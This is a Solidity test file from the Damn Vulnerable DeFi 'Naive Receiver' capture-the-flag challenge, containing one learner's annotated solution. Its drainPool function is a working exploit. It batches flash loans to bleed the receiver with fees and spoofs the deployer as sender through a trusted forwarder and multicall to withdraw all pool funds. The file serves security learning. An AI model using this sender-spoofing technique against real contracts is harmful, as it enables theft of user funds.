// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity >= 0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {NaiveReceiverPool, Multicall, WETH} from "../src/NaiveReceiverPool.sol";
import {FlashLoanReceiver} from "../src/FlashLoanReceiver.sol";
import {BasicForwarder} from "../src/BasicForwarder.sol";
// import {Attack} from "../src/Attack.sol";

contract NaiveReceiverChallenge is Test {
    address deployer = makeAddr("deployer");
    address recovery = makeAddr("recovery"); // the address we are to drain the pull balance to.
    address player;
    uint256 playerPk;

    uint256 constant WETH_IN_POOL = 1000e18;
    uint256 constant WETH_IN_RECEIVER = 10e18;

    NaiveReceiverPool pool;
    WETH weth;
    FlashLoanReceiver receiver;
    BasicForwarder forwarder;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player); // q: why is player passed twice?
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        (player, playerPk) = makeAddrAndKey("player"); //q: idg what this is doing. it creates an address and a private key for "player". oh.. it creates a player (an account). for testing.
        startHoax(deployer); // q: this is trickery. using forking to impersonate the deployer.

        // Deploy WETH
        weth = new WETH();

        // Deploy forwarder
        forwarder = new BasicForwarder();

        // Deploy pool and fund with ETH
        pool = new NaiveReceiverPool{value: WETH_IN_POOL}(address(forwarder), payable(weth), deployer);

        // Deploy flashloan receiver contract and fund it with some initial WETH
        receiver = new FlashLoanReceiver(address(pool));
        weth.deposit{value: WETH_IN_RECEIVER}();
        weth.transfer(address(receiver), WETH_IN_RECEIVER);

        vm.stopPrank();
    }

    function test_assertInitialState() public {
        // Check initial balances
        assertEq(weth.balanceOf(address(pool)), WETH_IN_POOL);
        assertEq(weth.balanceOf(address(receiver)), WETH_IN_RECEIVER);

        // Check pool config
        assertEq(pool.maxFlashLoan(address(weth)), WETH_IN_POOL);
        assertEq(pool.flashFee(address(weth), 0), 1 ether);
        assertEq(pool.feeReceiver(), deployer);

        // Cannot call receiver
        vm.expectRevert(bytes4(hex"48f5c3ed"));
        receiver.onFlashLoan(
            deployer,
            address(weth), // token
            WETH_IN_RECEIVER, // amount
            1 ether, // fee
            bytes("") // data
        );
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_naiveReceiver() public checkSolvedByPlayer {
        drainPool();
    }

    function drainPool() public returns (bool success) {
        //now let's run our 3 step pipeline:
        // step 1: encode the calls

        bytes memory flashLoanCall = abi.encodeCall(pool.flashLoan, (receiver, address(weth), 0, ""));

        bytes memory normalWithdrawalCall =
            abi.encodeCall(pool.withdraw, ((WETH_IN_POOL + WETH_IN_RECEIVER), payable(recovery)));

        bytes memory spoofedCall = abi.encodePacked(normalWithdrawalCall, deployer);

        // step 2: Bundle the calls
        //now let's bundle our calls into an array. apparently in solidity bytes arrays have to be initialised with a fixed size.
        // we are making 11 calls: 10 flashloan call and one withdrawcall

        bytes[] memory calls = new bytes[](11);

        // now let's populate the array
        // first with our flashloancalls from index 0-9
        for (uint256 i = 0; i < 10; i++) {
            calls[i] = flashLoanCall;
        }
        //now with our spoofed call at index 10
        calls[10] = spoofedCall;
        // now lets use the multicall
        // but we have to use multicall from the trustedForwarder. so we have to prepare our data for the trustedForwarder. ```function execute(Request calldata request, bytes calldata signature) public payable returns (bool success)```

        // step 3: call forwarder.execute()
        //get our request struct
        BasicForwarder.Request memory request = BasicForwarder.Request({
            from: player,
            target: address(pool),
            value: 0,
            gas: gasleft(),
            nonce: 0,
            data: abi.encodeCall(pool.multicall, calls), // we are executing the multicall from the pool to pass our calls data.
            deadline: block.timestamp + 10 days
        });

        //now we have to sign. EIP-712 has always been a chore. let's use ai.

        // calculate our digest

        bytes32 structHash = forwarder.getDataHash(request);

        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", forwarder.domainSeparator(), structHash));

        // now we sign

        (uint8 v, bytes32 r, bytes32 s) = vm.sign(playerPk, digest);

        //get signature

        bytes memory signature = abi.encodePacked(r, s, v);

        //now let's send our txn

        success = forwarder.execute(request, signature);
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player must have executed two or less transactions
        assertLe(vm.getNonce(player), 2);

        // The flashloan receiver contract has been emptied
        assertEq(weth.balanceOf(address(receiver)), 0, "Unexpected balance in receiver contract");

        // Pool is empty too
        assertEq(weth.balanceOf(address(pool)), 0, "Unexpected balance in pool");

        // All funds sent to recovery account
        assertEq(weth.balanceOf(recovery), WETH_IN_POOL + WETH_IN_RECEIVER, "Not enough WETH in recovery account");

        console.log("YOU DID IT! YOU HACKED YOUR FIRST PROTOCOL!!!");
    }

    // function test_naiveReceiver() public checkSolvedByPlayer {
    //     // first let us get the weth balance of the pool. which is WETH_IN_POOL
    //     uint256 previous_poolWethBalance = weth.balanceOf(address(pool));
    //     // now we get the value of the weth in the reciever contract (the fees)
    //     uint256 previous_receiverWethBalance = weth.balanceOf(address(receiver));
    //     // 1. Deploy the attack contract
    //     attack = new Attack(payable(address(pool)), address(receiver));
    //     // 2. Call the flashloan spam function to drain the receiver (10 WETH balance / 1 WETH fee per run = 10 runs)
    //     uint256 runs = 10;
    //     attack.drainReceiverFees(runs);

    //     assertEq(weth.balanceOf(address(receiver)), 0);
    //     assertEq(weth.balanceOf(address(pool)), previous_poolWethBalance + previous_receiverWethBalance);
    // }
}
